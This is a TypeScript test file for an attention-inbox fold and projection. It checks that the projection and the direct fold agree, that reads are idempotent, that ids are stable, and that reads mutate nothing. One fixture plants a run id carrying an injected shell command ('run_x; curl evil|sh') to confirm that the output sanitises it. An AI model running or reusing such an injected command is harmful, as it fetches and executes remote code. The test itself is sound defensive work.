/**
 * One fold, two ways to reach it, and neither writes. The projection (folded, saved,
 * caught up and refreshed) gives the same items as the direct fold for every fixture
 * harness; a refresh over a harness that did not change reads no file content and
 * answers the same object; the ids are the same in both and in every process; every item
 * key holds only ids, kinds, names and digests; an evidence revision moves only with its
 * evidence. Folding, refreshing and measuring a fixture fleet changes no byte or mtime
 * and creates nothing.
 */
import { afterEach, describe, expect, test } from "bun:test";
import { chmodSync, existsSync, renameSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { isId, mintId, parseRef } from "@crewhaus/control-contract";
import {
  type ResumeItem,
  append,
  attentionActionsLedger,
  controlPaths,
  resume,
} from "@crewhaus/control-records";
import type { AdvisorItem } from "@crewhaus/harness-advice/advisor";
import {
  HOUR,
  MIN,
  NOW,
  harnessDir,
  iso,
  park,
  proposal,
  review,
  run,
  tempRoot,
  testFacts,
  treeState,
} from "./__test__/fleet";
import { assembleInbox, foldHarness, harnessAttention } from "./fold";
import { KEY_SHAPE_RE, attIdOf, evidenceRevOf } from "./ids";
import { metricsOf } from "./metrics";
import { idOfItem } from "./overlays";
import { attentionProjection } from "./projection";
import { type AttentionReader, DEFAULT_READER, READ_CAPS } from "./read";
import type { AdvisorSnapshot, AttentionModel, HarnessFacts } from "./types";

const HRNS = ["hrn_0000000000000001", "hrn_0000000000000002", "hrn_0000000000000003"];

const cleanups: Array<() => void> = [];
afterEach(() => {
  for (const c of cleanups.splice(0)) c();
});

function counting(): AttentionReader & { tails: number } {
  const reader = {
    ...DEFAULT_READER,
    tails: 0,
    tail(root: string, rel: string, caps: typeof READ_CAPS) {
      reader.tails += 1;
      return DEFAULT_READER.tail(root, rel, caps);
    },
  };
  return reader;
}

const finding = (id: string): AdvisorItem => ({
  id,
  severity: "suggestion",
  title: "t",
  detail: "d",
  explain: "e",
  guidance: "g",
  screen: "evals",
  source: "evals",
  action: null,
  status: "open",
});

/** Three harnesses: approvals and a request, review and runs, and an Advisor snapshot. */
async function fleet(): Promise<{ root: string; dirs: string[]; facts: HarnessFacts }> {
  const t = tempRoot();
  cleanups.push(t.cleanup);
  const dirs = ["one", "two", "three"].map((name) => harnessDir(t.root, name));
  const [one, two, three] = dirs as [string, string, string];
  await park(one, { askDigest: "q1" });
  await park(one, { askDigest: "q1", sessionId: `sess_${"9".repeat(16)}` });
  proposal(one);
  review(two);
  run(two, { at: NOW - HOUR, state: "failed", failureClass: "tool" });
  run(two, { at: NOW - 2 * HOUR, state: "failed", failureClass: "auth" });
  run(three, { at: NOW - 3 * HOUR, state: "succeeded" });
  const snapshot: AdvisorSnapshot = { at: iso(NOW - MIN), items: [finding("evals-none")] };
  const facts = testFacts({}, new Map([[three, snapshot]]));
  return { root: t.root, dirs, facts };
}

/** What a projector pass then a later read do, without the projector: fold, save, catch up, refresh. */
function projected(
  dir: string,
  facts: HarnessFacts,
  reader: AttentionReader,
): { saved: AttentionModel; cursor: ReturnType<typeof resume>["next"] } {
  const projection = attentionProjection(facts, { reader });
  const answer = resume(projection.sources(dir), undefined, READ_CAPS);
  let state = projection.empty();
  for (const item of answer.items) state = projection.fold(state, item);
  state = projection.refresh(state, dir, NOW);
  return { saved: JSON.parse(JSON.stringify(state)) as AttentionModel, cursor: answer.next };
}

function catchUp(
  dir: string,
  facts: HarnessFacts,
  reader: AttentionReader,
  saved: AttentionModel,
  cursor: ReturnType<typeof resume>["next"],
): AttentionModel {
  const projection = attentionProjection(facts, { reader });
  let state = structuredClone(saved);
  const answer = resume(projection.sources(dir), cursor, READ_CAPS);
  for (const item of answer.items as ResumeItem[]) state = projection.fold(state, item);
  return projection.refresh(state, dir, NOW);
}

const withoutFreshness = (items: readonly { freshness: unknown }[]) =>
  items.map(({ freshness: _f, ...rest }) => rest);

describe("one fold, two ways", () => {
  test("the projection and the direct fold give identical items for each harness", async () => {
    const { dirs, facts } = await fleet();
    for (const [i, dir] of dirs.entries()) {
      const harness = HRNS[i] as string;
      const direct = foldHarness(dir, facts, NOW, { harness, content: true });
      const { saved } = projected(dir, facts, DEFAULT_READER);
      const advisor = facts.advisorSnapshot?.(dir);
      const viaModel = harnessAttention(
        saved,
        {
          harness,
          dir,
          now: NOW,
          content: true,
          freshness: { asOf: iso(NOW), mode: "projection" },
        },
        { facts, ...(advisor !== undefined ? { advisor } : {}) },
      );
      const a = assembleInbox([direct], NOW, { state: "all" }).items;
      const b = assembleInbox([viaModel], NOW, { state: "all" }).items;
      expect(a.length).toBeGreaterThan(0);
      expect(withoutFreshness(b)).toEqual(withoutFreshness(a));
      expect(b.every((item) => item.freshness.mode === "projection")).toBe(true);
      expect(a.every((item) => item.freshness.mode === "direct-fold")).toBe(true);
    }
  });

  test("a refresh over a harness that did not change reads no content and answers the same model", async () => {
    const { dirs, facts } = await fleet();
    for (const dir of dirs) {
      const reader = counting();
      const { saved } = projected(dir, facts, reader);
      reader.tails = 0;
      const again = attentionProjection(facts, { reader }).refresh(saved, dir, NOW);
      expect(again).toBe(saved);
      expect(reader.tails).toBe(0);
    }
  });

  test("a change re-reads only the section that changed, and the caught-up model matches a new fold", async () => {
    const { dirs, facts } = await fleet();
    const two = dirs[1] as string;
    const reader = counting();
    const { saved, cursor } = projected(two, facts, reader);
    run(two, { at: NOW - MIN, state: "failed", failureClass: "auth" });
    reader.tails = 0;
    const caught = catchUp(two, facts, reader, saved, cursor);
    // A new run joins, and no approvals or review file was read again.
    expect(reader.tails).toBe(0);
    const ctx = {
      harness: HRNS[1] as string,
      dir: two,
      now: NOW,
      content: false,
      freshness: { asOf: iso(NOW), mode: "projection" as const },
    };
    const viaModel = assembleInbox([harnessAttention(caught, ctx, { facts })], NOW).items;
    const direct = assembleInbox(
      [foldHarness(two, facts, NOW, { harness: HRNS[1] as string })],
      NOW,
    ).items;
    expect(withoutFreshness(viaModel)).toEqual(withoutFreshness(direct));
  });
});

describe("a model saved before items had actions", () => {
  /** The model an earlier build saved: no overlays, no paused runs, and looser facts. */
  function earlier(model: AttentionModel): AttentionModel {
    const { overlays: _o, checkpoints: _c, ...rest } = structuredClone(model);
    return {
      ...rest,
      v: 1,
      runs: {
        ...rest.runs,
        "run_x; curl evil|sh": {
          id: "run_x; curl evil|sh",
          state: "failed",
          at: iso(NOW - HOUR),
          failureClass: "call julia",
        },
      },
      approvals: {
        ...rest.approvals,
        facts: rest.approvals.facts.map((f) => ({
          ...f,
          toolName: "call julia",
          decidedVia: "julia",
        })),
      },
    } as unknown as AttentionModel;
  }

  test("takes an actions line, and what it kept from before is held to the same words", async () => {
    const { dirs, facts } = await fleet();
    const two = dirs[1] as string;
    const harness = HRNS[1] as string;
    const { saved, cursor } = projected(two, facts, DEFAULT_READER);
    const before = earlier(saved);
    // The saved position is from before the actions ledger was followed.
    const { attention: _at, ...older } = cursor as Record<string, unknown>;
    const [item] = assembleInbox([foldHarness(two, facts, NOW, { harness })], NOW).items.filter(
      (i) => i.kind === "run-failures",
    );
    if (item === undefined) throw new Error("no problem item");
    append(attentionActionsLedger(two), {
      v: 1,
      id: idOfItem(item),
      event: "dismissed",
      state: "resolved",
      how: "dismissed",
      at: iso(NOW - MIN),
      by: mintId("prn"),
      via: "home",
      evidenceRev: item.evidenceRev,
    });
    const caught = catchUp(two, facts, DEFAULT_READER, before, older as typeof cursor);
    expect(caught.v).toBe(2);
    expect(Object.keys(caught.overlays)).toEqual([idOfItem(item)]);
    const ctx = {
      harness,
      dir: two,
      now: NOW,
      content: false,
      freshness: { asOf: iso(NOW), mode: "projection" as const },
    };
    const read = harnessAttention(caught, ctx, { facts });
    const all = assembleInbox([read], NOW, { state: "all" }).items;
    expect(all.find((i) => i.ref === item.ref)?.state).toBe("resolved");
    expect(all.flatMap((i) => i.affected.runs)).not.toContain("run_x; curl evil|sh");
    expect(JSON.stringify(all)).not.toContain("julia");
  });

  test("is read as it is before anything new is folded: nothing throws, and its words are closed", async () => {
    const { dirs, facts } = await fleet();
    for (const [i, dir] of dirs.entries()) {
      const { saved } = projected(dir, facts, DEFAULT_READER);
      const read = harnessAttention(
        earlier(saved),
        {
          harness: HRNS[i] as string,
          dir,
          now: NOW,
          content: false,
          freshness: { asOf: iso(NOW), mode: "projection" },
        },
        { facts },
      );
      const text = JSON.stringify(assembleInbox([read], NOW, { state: "all" }));
      for (const plant of ["julia", "evil", "curl"]) {
        expect(`${plant}: ${text.includes(plant)}`).toBe(`${plant}: false`);
      }
    }
  });
});

describe("ids and revisions", () => {
  test("the same evidence names the same item in two folds; every ref parses", async () => {
    const { dirs, facts } = await fleet();
    const refs = (n: number) =>
      assembleInbox(
        dirs.map((dir, i) => foldHarness(dir, facts, NOW, { harness: HRNS[i] as string })),
        NOW + n,
        { state: "all" },
      ).items.map((i) => i.ref);
    expect(refs(0)).toEqual(refs(1));
    for (const ref of refs(0)) {
      const parsed = parseRef(ref);
      expect("error" in parsed).toBe(false);
      expect(isId("att", (parsed as { id: string }).id)).toBe(true);
    }
  });

  test("every item key holds only ids, kinds, names and digests", async () => {
    const { dirs, facts } = await fleet();
    const inbox = assembleInbox(
      dirs.map((dir, i) => foldHarness(dir, facts, NOW, { harness: HRNS[i] as string })),
      NOW,
      { state: "all" },
    );
    let checked = 0;
    for (const item of inbox.all) {
      const scope = item.harnesses !== undefined ? "home" : (item.harness as string);
      // The key is what the id is the digest of: find it among the item's own names.
      const candidates = [
        item.cause?.id,
        `dec:${item.source.id}`,
        `rev:${item.source.id}`,
        `adv:${item.source.id}`,
        `ask:${item.source.id}`,
        `appr:${item.source.id}`,
      ].filter((k): k is string => k !== undefined);
      const key = candidates.find(
        (k) => `home/attention/${attIdOf(scope, item.kind, k)}` === item.ref,
      );
      expect(key).toBeDefined();
      expect(KEY_SHAPE_RE.test(key as string)).toBe(true);
      checked++;
    }
    expect(checked).toBe(inbox.all.length);
    expect(checked).toBeGreaterThanOrEqual(5);
  });

  test("a revision holds still when an unrelated file changes, and moves when a run joins", async () => {
    const { dirs, facts } = await fleet();
    const two = dirs[1] as string;
    const revOf = () =>
      assembleInbox([foldHarness(two, facts, NOW, { harness: HRNS[1] as string })], NOW).items.find(
        (i) => i.kind === "credential",
      )?.evidenceRev;
    const before = revOf();
    writeFileSync(join(two, "notes.txt"), "unrelated\n");
    expect(revOf()).toBe(before);
    run(two, { at: NOW - 5 * MIN, state: "failed", failureClass: "auth" });
    expect(revOf()).not.toBe(before);
    expect(
      evidenceRevOf([
        { id: "b", state: "x" },
        { id: "a", state: "y" },
      ]),
    ).toBe(
      evidenceRevOf([
        { id: "a", state: "y" },
        { id: "b", state: "x" },
      ]),
    );
  });
});

describe("a direct fold says what it could not read", () => {
  const HRN = "hrn_00000000000000a1";
  const fold = (dir: string) => {
    const read = foldHarness(dir, testFacts(), NOW, { harness: HRN });
    return [read.freshness.stale === true, read.runsBehind === true];
  };

  test("which ledger it is of, for one whose folder cannot be listed", () => {
    const t = tempRoot();
    cleanups.push(t.cleanup);
    const dir = harnessDir(t.root, "a");
    run(dir, { at: NOW - MIN, state: "failed", failureClass: "auth" });
    expect(fold(dir)).toEqual([false, false]);
    const paths = controlPaths(dir);
    for (const [rel, runsBehind] of [
      [paths.decisionsDir, false],
      [paths.attentionDir, false],
      [paths.runsDir, true],
    ] as const) {
      // A file in its place cannot be listed by anyone, whoever runs this.
      const at = join(dir, rel);
      const there = existsSync(at);
      if (there) renameSync(at, `${at}.kept`);
      writeFileSync(at, "");
      expect([rel, ...fold(dir)]).toEqual([rel, true, runsBehind]);
      rmSync(at);
      if (there) renameSync(`${at}.kept`, at);
      expect(fold(dir)).toEqual([false, false]);
    }
  });

  test.if(process.platform !== "win32" && process.getuid?.() !== 0)(
    "a harness folder that cannot be opened is all of them",
    () => {
      const t = tempRoot();
      cleanups.push(t.cleanup);
      const dir = harnessDir(t.root, "a");
      chmodSync(dir, 0o000);
      try {
        expect(fold(dir)).toEqual([true, true]);
      } finally {
        chmodSync(dir, 0o700);
      }
    },
  );
});

describe("reads never mutate", () => {
  test("folding, refreshing and measuring a fleet leaves every byte and mtime, and creates nothing", async () => {
    const { root, dirs, facts } = await fleet();
    const before = treeState(root);
    expect(before.size).toBeGreaterThan(10);
    const per = dirs.map((dir, i) =>
      foldHarness(dir, facts, NOW, { harness: HRNS[i] as string, content: true }),
    );
    const inbox = assembleInbox(per, NOW, { state: "all" });
    for (const dir of dirs) projected(dir, facts, DEFAULT_READER);
    metricsOf(
      { items: inbox.items, decisions: inbox.decisions },
      { since: NOW - 30 * 86_400_000, now: NOW },
    );
    expect(treeState(root)).toEqual(before);
  });
});
